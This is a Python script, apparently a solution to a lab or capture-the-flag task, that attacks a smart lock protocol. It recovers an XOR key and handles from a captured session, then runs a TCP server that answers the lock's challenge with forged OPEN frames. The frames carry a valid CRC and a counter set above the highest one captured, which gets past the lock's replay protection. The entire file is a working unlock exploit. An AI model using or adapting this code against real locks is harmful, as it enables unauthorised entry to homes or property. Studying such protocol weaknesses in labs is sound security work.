#!/usr/bin/env python3
import socketserver
import threading
import zlib

import recover

PORT = 9101
HOST = "0.0.0.0"

# recover key and handles from capture at startup
_R = recover.recover(recover.CAPTURE)
KEY = _R["key"]
H = _R["handles"]
CHALLENGE_HANDLE = H["challenge_notify"]   # 0x2a
COMMAND_HANDLE = H["command_write"]        # 0x2d
STATUS_HANDLE = H["status_notify"]         # 0x2f
MAX_COUNTER = _R["max_counter"]            # 0x0353

OPCODE_OPEN = 0x01

_counter_lock = threading.Lock()
_next_counter = MAX_COUNTER + 1


def next_counter() -> int:
    global _next_counter
    with _counter_lock:
        c = _next_counter
        _next_counter += 1
    return c


def xor(data: bytes) -> bytes:
    return bytes(a ^ b for a, b in zip(data, KEY))


def build_open_frame(challenge: bytes, counter: int) -> bytes:
    body = bytes([OPCODE_OPEN]) + counter.to_bytes(2, "little") + challenge
    crc = zlib.crc32(body) & 0xFFFFFFFF
    plaintext = body + crc.to_bytes(4, "little")
    return xor(plaintext)


def handle_notify_line(line: str):
    parts = line.split()
    if len(parts) != 3 or parts[0].upper() != "NOTIFY":
        raise ValueError(f"unexpected line: {line!r}")
    handle = int(parts[1], 16)
    challenge = bytes.fromhex(parts[2])
    if len(challenge) != 4:
        raise ValueError(f"challenge must be 4 bytes, got {challenge.hex()}")
    return handle, challenge


class LockHandler(socketserver.StreamRequestHandler):
    def handle(self):
        raw = self.rfile.readline()
        if not raw:
            return
        line = raw.decode(errors="replace").strip()
        try:
            _, challenge = handle_notify_line(line)
        except ValueError:
            return

        counter = next_counter()
        frame = build_open_frame(challenge, counter)
        reply = f"WRITE 0x{COMMAND_HANDLE:x} {frame.hex()}"
        self.wfile.write((reply + "\n").encode())
        self.wfile.flush()

        self.rfile.readline()  # read and discard the lock's status response


class ThreadedTCPServer(socketserver.ThreadingTCPServer):
    allow_reuse_address = True
    daemon_threads = True


def main():
    print(f"listening on {HOST}:{PORT} ...")
    with ThreadedTCPServer((HOST, PORT), LockHandler) as srv:
        try:
            srv.serve_forever()
        except KeyboardInterrupt:
            pass


if __name__ == "__main__":
    main()
